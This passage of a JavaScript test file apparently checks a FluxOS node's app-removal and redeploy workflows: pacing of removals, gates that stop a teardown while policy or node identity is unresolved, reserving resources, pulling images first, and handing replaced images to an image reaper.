        const published = sinon.spy(fluxEventBus, 'publish');
        const stoodDown = turnOwnedBy(OWN_KEY);
        await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(stoodDown, 2 * PASS_S));
        geolocationVerdict.rejects(new Error('database busy'));
        let owned = stoodDown + 1;
        while (!handbackTurns.ownsTurn(HOLDERS, OWN, owned)) owned += 1;

        await advancedWorkflows.checkAndRemoveApplicationInstance(passInto(owned + 1, 2 * PASS_S));

        expect(releases(published)).to.deep.equal([{ identifier: 'server_appone', reason: 'OWNED_TURN_PASSED' }]);
      });

      it('stands for election again on the table no longer placing it wrong, whatever its own report', async () => {
        const published = sinon.spy(fluxEventBus, 'publish');
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());
        geolocationVerdict.resolves({ verdict: hwRequirements.GeoVerdict.FAIL, source: hwRequirements.GeoSource.SELF, reason: 'report' });

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        expect(releases(published)).to.deep.equal([{ identifier: 'server_appone', reason: 'NOT_LEAVING' }]);
      });

      it('stays stood down while the app is still misplaced', async () => {
        const published = sinon.spy(fluxEventBus, 'publish');
        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        await advancedWorkflows.checkAndRemoveApplicationInstance(ownTurn());

        expect(releases(published)).to.deep.equal([]);
      });
    });
  });

  describe('pacing', () => {
    it('gives up at most one app per pass', async () => {
      // Two removals in one pass would take two instances off the network before
      // the spawner has replaced either.
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo', 'appthree'));
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnce(appUninstaller.removeAppLocally);
    });

    it('does nothing at all when the node does not know its own address', async () => {
      fluxNetworkHelper.getLocalSocketAddress.resolves(null);
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does nothing while the daemon is not synced', async () => {
      generalService.checkSynced.resolves(false);
      residentialNodeDosService.isEvacuating.returns(true);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });
  });
});

// A redeploy reads the app's installed specification from its local row: this
// stubs that row with a well-formed one for the app named.
function stubInstalledRow(appName, fields = {}) {
  sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
  sinon.stub(dbHelper, 'findOneInDatabase').resolves({
    ...fields,
    version: 4,
    name: appName,
    description: `${appName} app`,
    owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
    instances: 3,
    compose: [{
      name: 'web',
      description: 'web component',
      repotag: 'nginx:latest',
      ports: [],
      domains: [],
      environmentParameters: [],
      commands: [],
      containerPorts: [],
      containerData: '/data',
      cpu: 0.1,
      ram: 100,
      hdd: 1,
      tiered: false,
    }],
  });
}

describe('a redeploy asks what it may rebuild before it takes anything down', () => {
  // A redeploy is an uninstall followed by an install. Both of the conditions
  // below are read only by the installer, so reached in their own time they are
  // reached after the app is already down - with no containers, no local row, and
  // nothing that reconciles an app with no row.
  const pinnedSpec = (nodes) => ({
    version: 8, name: 'pinnedapp', owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC', nodes,
  });

  let appUninstaller;
  let fluxNetworkHelper;
  let generalService;
  let globalState;
  let serviceHelper;
  let res;

  beforeEach(() => {
    /* eslint-disable global-require */
    appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
    fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
    generalService = require('../../ZelBack/src/services/generalService');
    globalState = require('../../ZelBack/src/services/utils/globalState');
    serviceHelper = require('../../ZelBack/src/services/serviceHelper');
    /* eslint-enable global-require */
    resetGlobalState();
    globalState.policyReady = true;
    sinon.stub(serviceHelper, 'delay').resolves();
    sinon.stub(appUninstaller, 'removeAppLocally').resolves();
    sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves('192.168.1.5:16127');
    sinon.stub(generalService, 'obtainNodeCollateralInformation').resolves({ txhash: 'aa'.repeat(32), txindex: 0 });
    // docker holds no containers
    sinon.stub(Dockerode.prototype, 'listContainers').resolves([]);
    res = { write: sinon.stub(), flush: sinon.stub() };
  });

  afterEach(() => {
    sinon.restore();
    resetGlobalState();
  });

  it('lets an unpinned app through when the policy is in hand', async () => {
    const proceed = await advancedWorkflows.mayTearDownToRebuild({ name: 'plainapp', nodes: [] }, res);

    expect(proceed).to.be.true;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
  });

  it('declines while the policy is unobtained, and leaves the app where it is', async () => {
    globalState.policyReady = false;

    const proceed = await advancedWorkflows.mayTearDownToRebuild({ name: 'plainapp', nodes: [] }, res);

    expect(proceed, 'the teardown must not start').to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.match(/policy/i);
  });

  // A rebuilt app starts, and boot has yet to decide whether this one may.
  it('declines while boot has not confirmed the node still holds the app, and leaves it where it is', async () => {
    globalState.unconfirmedApps.set('plainapp', Symbol('plainapp'));

    const proceed = await advancedWorkflows.mayTearDownToRebuild({ name: 'plainapp', nodes: [] }, res);

    expect(proceed, 'the teardown must not start').to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.include('redeploy deferred');
  });

  it('takes nothing down for an app whose spec names other nodes, which the give-up pass hands back', async () => {
    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec(['10.0.0.9:16127']), res);

    expect(proceed, 'the redeploy must not continue').to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.match(/names nodes that do not include this one/);
  });

  it('proceeds when the spec names this node by address', async () => {
    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec(['192.168.1.5:16127']), res);

    expect(proceed).to.be.true;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
  });

  it('proceeds when the spec names this node by collateral outpoint', async () => {
    const outpoint = `${'aa'.repeat(32)}:0`;

    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec([outpoint]), res);

    expect(proceed).to.be.true;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
  });

  it('defers rather than handing back an app it cannot place itself against', async () => {
    // Neither identifier resolved, so whether the spec names this node is unknown.
    // Unknown read as "not named" deletes an app that belongs here.
    fluxNetworkHelper.getLocalSocketAddress.resolves(null);
    generalService.obtainNodeCollateralInformation.rejects(new Error('daemon unreachable'));

    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec(['10.0.0.9:16127']), res);

    expect(proceed).to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.match(/names this node/i);
  });

  // AN ENTRY NAMES A NODE BY ONE OF TWO FORMS, so an identifier this node cannot form is not
  // a narrower answer - it is the loss of its ability to recognise that whole form. Read as
  // "not named", these two delete an app the spec names.
  it('defers rather than handing back an outpoint pin it cannot resolve its collateral for', async () => {
    generalService.obtainNodeCollateralInformation.rejects(new Error('daemon unreachable'));
    const outpoint = `${'aa'.repeat(32)}:0`;

    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec([outpoint]), res);

    expect(proceed).to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.match(/names this node/i);
  });

  it('defers rather than handing back an address pin it cannot resolve its address for', async () => {
    fluxNetworkHelper.getLocalSocketAddress.resolves(null);

    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec(['192.168.1.5:16127']), res);

    expect(proceed).to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
  });

  it('says a pin names other nodes before it waits for the policy', async () => {
    globalState.policyReady = false;

    const proceed = await advancedWorkflows.mayTearDownToRebuild(pinnedSpec(['10.0.0.9:16127']), res);

    expect(proceed).to.be.false;
    sinon.assert.notCalled(appUninstaller.removeAppLocally);
    expect(res.write.firstCall.args[0]).to.match(/names nodes that do not include this one/);
  });

  describe('the callers stop at it', () => {
    beforeEach(() => stubInstalledRow('plainapp'));

    // The soft path never calls removeAppLocally, so what separates a refused
    // redeploy from one that ran is what reached the caller: a refusal is the only
    // thing written.
    it('softRedeploy takes nothing down while the gate is shut', async () => {
      globalState.policyReady = false;

      await advancedWorkflows.softRedeploy('plainapp', res);

      expect(res.write.callCount, 'the refusal is the whole of the answer').to.equal(1);
      expect(res.write.firstCall.args[0]).to.match(/policy/i);
    });

    it('a canary: softRedeploy with the gate open goes past it', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));

      await advancedWorkflows.softRedeploy('plainapp', res);

      expect(res.write.firstCall.args[0], 'the same call must get past the gate').to.match(/Soft redeploy of plainapp failed/);
    });

    it('hardRedeploy takes nothing down while the gate is shut', async () => {
      globalState.policyReady = false;

      await advancedWorkflows.hardRedeploy('plainapp', res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('hardRedeploy leaves a running app alone when it fails before the teardown', async () => {
      sinon.stub(globalState.unconfirmedApps, 'has').throws(new Error('connection timed out'));

      await advancedWorkflows.hardRedeploy('plainapp', res);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      expect(res.write.lastCall.args[0]).to.match(/before the app was taken down/);
    });

    it('a canary: hardRedeploy with the gate open reaches the teardown', async () => {
      sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
      await advancedWorkflows.hardRedeploy('plainapp', res);

      sinon.assert.called(appUninstaller.removeAppLocally);
    });
  });

  // No other app's install takes the room a redeploy's teardown frees.
  describe('room for the specification a redeploy moves to', () => {
    beforeEach(() => stubInstalledRow('plainapp'));

    it('is reserved before the app is taken down', async () => {
      const admit = sinon.stub(hwRequirements, 'admitApp').resolves();

      await advancedWorkflows.hardRedeploy('plainapp', res);

      sinon.assert.calledWithMatch(admit, { name: 'plainapp' });
      sinon.assert.callOrder(admit, appUninstaller.removeAppLocally);
    });

    it('is what the redeploy waits on: refused, the app is left running', async () => {
      const admit = sinon.stub(hwRequirements, 'admitApp').rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));

      await advancedWorkflows.hardRedeploy('plainapp', res);

      sinon.assert.calledOnce(admit);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('is reserved before a soft redeploy pulls anything, and a refusal is its answer', async () => {
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      const pull = sinon.stub(appInstaller, 'verifyAndPullImage').rejects(new Error('stop here'));
      const admit = sinon.stub(hwRequirements, 'admitApp').rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));

      await advancedWorkflows.softRedeploy('plainapp', res);

      sinon.assert.calledOnce(admit);
      sinon.assert.calledWithMatch(admit, { name: 'plainapp' });
      sinon.assert.notCalled(pull);
      expect(res.write.lastCall.args[0]).to.include('Insufficient RAM');
    });
  });
});

// A hard redeploy writes the app's row again; the row's hash and height are what
// the expiry sweep and the node's announcements read.
describe('a hard redeploy keeps the app\'s hash and height', () => {
  afterEach(() => {
    sinon.restore();
    resetGlobalState();
  });

  it('reinstalls the app with the hash and height of its row', async () => {
    resetGlobalState();
    // eslint-disable-next-line global-require
    require('../../ZelBack/src/services/utils/globalState').policyReady = true;
    stubInstalledRow('plainapp', { hash: 'installedhash', height: 2950000 });
    sinon.stub(serviceHelper, 'delay').resolves();
    // docker holds no containers
    sinon.stub(Dockerode.prototype, 'listContainers').resolves([]);
    // eslint-disable-next-line global-require
    const rebuildApp = sinon.stub(require('../../ZelBack/src/services/appLifecycle/appRebuild'), 'rebuildApp').resolves(InstallOutcome.INSTALLED);

    await advancedWorkflows.hardRedeploy('plainapp', null);

    sinon.assert.calledOnce(rebuildApp);
    expect(rebuildApp.firstCall.args[0]).to.include({ name: 'plainapp', hash: 'installedhash', height: 2950000 });
  });
});

describe('a soft redeploy has every image on the node before it takes the app down', () => {
  /* eslint-disable global-require */
  const generalService = require('../../ZelBack/src/services/generalService');
  const fluxosTrial = require('../../ZelBack/src/services/utils/fluxosTrial');
  /* eslint-enable global-require */

  const component = (name) => ({
    name,
    description: `${name} component`,
    repotag: `runonflux/${name}:latest`,
    ports: [],
    domains: [],
    environmentParameters: [],
    commands: [],
    containerPorts: [],
    containerData: '/data',
    cpu: 0.1,
    ram: 100,
    hdd: 1,
    tiered: false,
  });
  const appSpec = () => ({
    version: 4,
    name: 'imageapp',
    description: 'an app on images a registry moves',
    owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
    compose: [component('web'), component('api')],
    instances: 3,
    nodes: [],
  });

  let res;

  beforeEach(() => {
    resetGlobalState();
    // eslint-disable-next-line global-require
    require('../../ZelBack/src/services/utils/globalState').policyReady = true;
    sinon.stub(serviceHelper, 'delay').resolves();
    sinon.stub(hwRequirements, 'admitApp').resolves();
    sinon.stub(fluxosTrial, 'settled').resolves();
    sinon.stub(generalService, 'nodeTier').resolves('cumulus');
    sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
    sinon.stub(dbHelper, 'findOneInDatabase').resolves(appSpec());
    sinon.stub(dbHelper, 'replaceOneInDatabase').resolves();
    sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
    sinon.stub(appNetworkLinker, 'checkAppNetworkRequirements').resolves();
    sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
    sinon.stub(appInstaller, 'ensureAppDockerNetwork').resolves();
    sinon.stub(appInstaller, 'installApplicationSoft').resolves(true);
    sinon.stub(appUninstaller, 'softUninstallComponent').resolves();
    // docker holds no containers unless a test says it does
    sinon.stub(Dockerode.prototype, 'listContainers').resolves([]);
    res = { write: sinon.stub(), flush: sinon.stub() };
  });

  afterEach(() => {
    sinon.restore();
    resetGlobalState();
  });

  it('pulls every component\'s image before the first container comes down', async () => {
    await advancedWorkflows.softRedeploy('imageapp', res);

    const pulled = appInstaller.verifyAndPullImage.getCalls().map((call) => call.args[0].repotag);
    expect(pulled).to.deep.equal(['runonflux/web:latest', 'runonflux/api:latest']);
    sinon.assert.callOrder(appInstaller.verifyAndPullImage, appUninstaller.softUninstallComponent);
    expect(appInstaller.verifyAndPullImage.lastCall.calledBefore(appUninstaller.softUninstallComponent.firstCall)).to.equal(true);
  });

  it('creates the containers from the images it pulled, pulling none again', async () => {
    await advancedWorkflows.softRedeploy('imageapp', res);

    sinon.assert.calledTwice(appInstaller.installApplicationSoft);
    appInstaller.installApplicationSoft.getCalls().forEach((call) => {
      expect(call.args[5]).to.include({ imagePulled: true });
    });
  });

  it('leaves the app as it was when an image cannot be had', async () => {
    appInstaller.verifyAndPullImage.onSecondCall().rejects(new Error('Architecture amd64 not supported by runonflux/api:latest'));

    await advancedWorkflows.softRedeploy('imageapp', res);

    sinon.assert.notCalled(appUninstaller.softUninstallComponent);
    sinon.assert.notCalled(appInstaller.installApplicationSoft);
    expect(res.write.lastCall.args[0]).to.match(/before the app was taken down/);
  });

  it('a plain soft redeploy replaces the containers without comparing images', async () => {
    const compare = sinon.stub(dockerServiceModule, 'containerImageMatch').resolves(dockerServiceModule.ImageMatch.SAME);

    await advancedWorkflows.softRedeploy('imageapp', res);

    sinon.assert.notCalled(compare);
    sinon.assert.calledTwice(appUninstaller.softUninstallComponent);
  });

  describe('onto the images the tags name', () => {
    it('leaves the app running when every container runs the image its tag names', async () => {
      sinon.stub(dockerServiceModule, 'containerImageMatch').resolves(dockerServiceModule.ImageMatch.SAME);

      const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(outcome).to.equal(advancedWorkflows.SoftRedeployOutcome.UNCHANGED);
      sinon.assert.calledTwice(appInstaller.verifyAndPullImage);
      sinon.assert.notCalled(appUninstaller.softUninstallComponent);
    });

    it('compares each container with its own component\'s tag', async () => {
      const compare = sinon.stub(dockerServiceModule, 'containerImageMatch').resolves(dockerServiceModule.ImageMatch.SAME);

      await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(compare.getCalls().map((call) => call.args)).to.deep.equal([
        ['fluxweb_imageapp', 'runonflux/web:latest'],
        ['fluxapi_imageapp', 'runonflux/api:latest'],
      ]);
    });

    it('redeploys when one container runs another image', async () => {
      const compare = sinon.stub(dockerServiceModule, 'containerImageMatch');
      compare.withArgs('fluxweb_imageapp').resolves(dockerServiceModule.ImageMatch.SAME);
      compare.withArgs('fluxapi_imageapp').resolves(dockerServiceModule.ImageMatch.DIFFERENT);

      const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(outcome).to.equal(advancedWorkflows.SoftRedeployOutcome.REDEPLOYED);
      sinon.assert.calledTwice(appUninstaller.softUninstallComponent);
    });

    // Below dockerService, at the docker client: what docker answers, and
    // dockerService's own reading of it.
    const dockerModem = Object.getPrototypeOf(new Dockerode().modem);
    const listed = (name) => ({ Id: `${name}-id`, Names: [`/${name}`], ImageID: 'sha256:running' });
    function dockerHolds(...names) {
      Dockerode.prototype.listContainers.callsFake(async ({ filters } = {}) => {
        const wanted = filters ? JSON.parse(filters).name ?? [] : names;
        return names.filter((name) => wanted.includes(name)).map(listed);
      });
      sinon.stub(Dockerode.Container.prototype, 'inspect').resolves({ Image: 'sha256:running' });
    }

    it('redeploys when docker has no container for a component', async () => {
      dockerHolds();

      const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(outcome).to.equal(advancedWorkflows.SoftRedeployOutcome.REDEPLOYED);
    });

    // eslint-disable-next-line no-restricted-syntax
    for (const [why, error] of [
      // docker-modem passes on the request's abort when its deadline ends it
      ['docker does not answer the image read in time', Object.assign(new Error('The operation was aborted'), { name: 'AbortError', code: 'ABORT_ERR' })],
      ['docker answers the image read with an error', Object.assign(new Error('(HTTP code 500) server error - '), { statusCode: 500 })],
    ]) {
      it(`takes nothing down when ${why}`, async () => {
        dockerHolds('fluxweb_imageapp', 'fluxapi_imageapp');
        sinon.stub(dockerModem, 'dial').callsFake((options, callback) => callback(error));

        const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

        expect(outcome).to.equal(advancedWorkflows.SoftRedeployOutcome.NOT_STARTED);
        sinon.assert.notCalled(appUninstaller.softUninstallComponent);
      });
    }

    it('takes nothing down when an image cannot be had', async () => {
      appInstaller.verifyAndPullImage.rejects(new Error('pull access denied'));
      const compare = sinon.stub(dockerServiceModule, 'containerImageMatch');

      const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(outcome).to.equal(advancedWorkflows.SoftRedeployOutcome.NOT_STARTED);
      sinon.assert.notCalled(compare);
      sinon.assert.notCalled(appUninstaller.softUninstallComponent);
    });

    it('is refused while another operation holds the app', async () => {
      let release;
      const held = operationRegistry.submit('imageapp', 'backup', () => new Promise((resolve) => { release = resolve; }));

      const outcome = await advancedWorkflows.softRedeployOntoTaggedImages('imageapp');

      expect(outcome).to.equal(null);
      sinon.assert.notCalled(appInstaller.verifyAndPullImage);
      release();
      await held;
    });
  });
});

describe('a redeploy hands the images it replaced to the image reaper', () => {
  let appUninstaller;
  let appInstaller;
  let fluxNetworkHelper;
  let generalService;
  let globalState;
  let serviceHelper;
  let imageReaper;
  let res;

  beforeEach(() => {
    /* eslint-disable global-require */
    appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
    appInstaller = require('../../ZelBack/src/services/appLifecycle/appInstaller');
    fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
    generalService = require('../../ZelBack/src/services/generalService');
    globalState = require('../../ZelBack/src/services/utils/globalState');
    serviceHelper = require('../../ZelBack/src/services/serviceHelper');
    imageReaper = require('../../ZelBack/src/services/appLifecycle/imageReaper');
    /* eslint-enable global-require */
    resetGlobalState();
    globalState.policyReady = true;
    stubInstalledRow('plainapp');
    sinon.stub(serviceHelper, 'delay').resolves();
    sinon.stub(appUninstaller, 'removeAppLocally').resolves();
    sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
    sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves('192.168.1.5:16127');
    sinon.stub(generalService, 'obtainNodeCollateralInformation').resolves({ txhash: 'aa'.repeat(32), txindex: 0 });
    sinon.stub(dockerServiceModule, 'getAppContainerObjects').resolves([
      { Names: ['/fluxfrontend_plainapp'], ImageID: 'sha256:old1' },
      { Names: ['/fluxbackend_plainapp'], ImageID: 'sha256:old2' },
      { Names: ['/fluxworker_plainapp'], ImageID: 'sha256:old1' },
    ]);
    sinon.stub(imageReaper, 'reclaimImages').resolves({ removed: 0, kept: 0, deferred: 0 });
    res = { write: sinon.stub(), flush: sinon.stub() };
  });

  afterEach(() => {
    sinon.restore();
    resetGlobalState();
  });

  it('hands over the images its containers ran when it began, once it no longer holds the app', async () => {
    let redeployHeld;
    imageReaper.reclaimImages.callsFake(async () => {
      redeployHeld = operationRegistry.anyHeldOfType('redeploy');
      return { removed: 0, kept: 0, deferred: 0 };
    });

    await advancedWorkflows.hardRedeploy('plainapp', res);

    sinon.assert.calledOnce(imageReaper.reclaimImages);
    expect(imageReaper.reclaimImages.firstCall.args[0]).to.deep.equal(['sha256:old1', 'sha256:old2']);
    expect(imageReaper.reclaimImages.firstCall.args[1].cause).to.equal('redeploy');
    expect(redeployHeld, 'the images were handed over while the redeploy held the app').to.equal(false);
    sinon.assert.callOrder(dockerServiceModule.getAppContainerObjects, appUninstaller.removeAppLocally);
  });

  it('hands over nothing when it is refused', async () => {
    const token = operationRegistry.acquire('plainapp', 'backup', 'test');

    const ran = await advancedWorkflows.hardRedeploy('plainapp', res, { wait: false });
    operationRegistry.release('plainapp', token);

    expect(ran).to.equal(false);
    sinon.assert.notCalled(imageReaper.reclaimImages);
  });

  it('leaves the images to the operation it is a step of', async () => {
    await operationRegistry.submit('plainapp', 'redeploy', (op) => advancedWorkflows.hardRedeploy('plainapp', res, { parent: op }), { owner: 'test' });

    sinon.assert.calledOnce(appUninstaller.removeAppLocally);
    sinon.assert.notCalled(imageReaper.reclaimImages);
  });

  it('hands over nothing when the app\'s containers cannot be listed', async () => {
    dockerServiceModule.getAppContainerObjects.rejects(new Error('connect ENOENT /var/run/docker.sock'));

    await advancedWorkflows.hardRedeploy('plainapp', res);

    sinon.assert.calledOnce(appUninstaller.removeAppLocally);
    sinon.assert.notCalled(imageReaper.reclaimImages);
  });
});
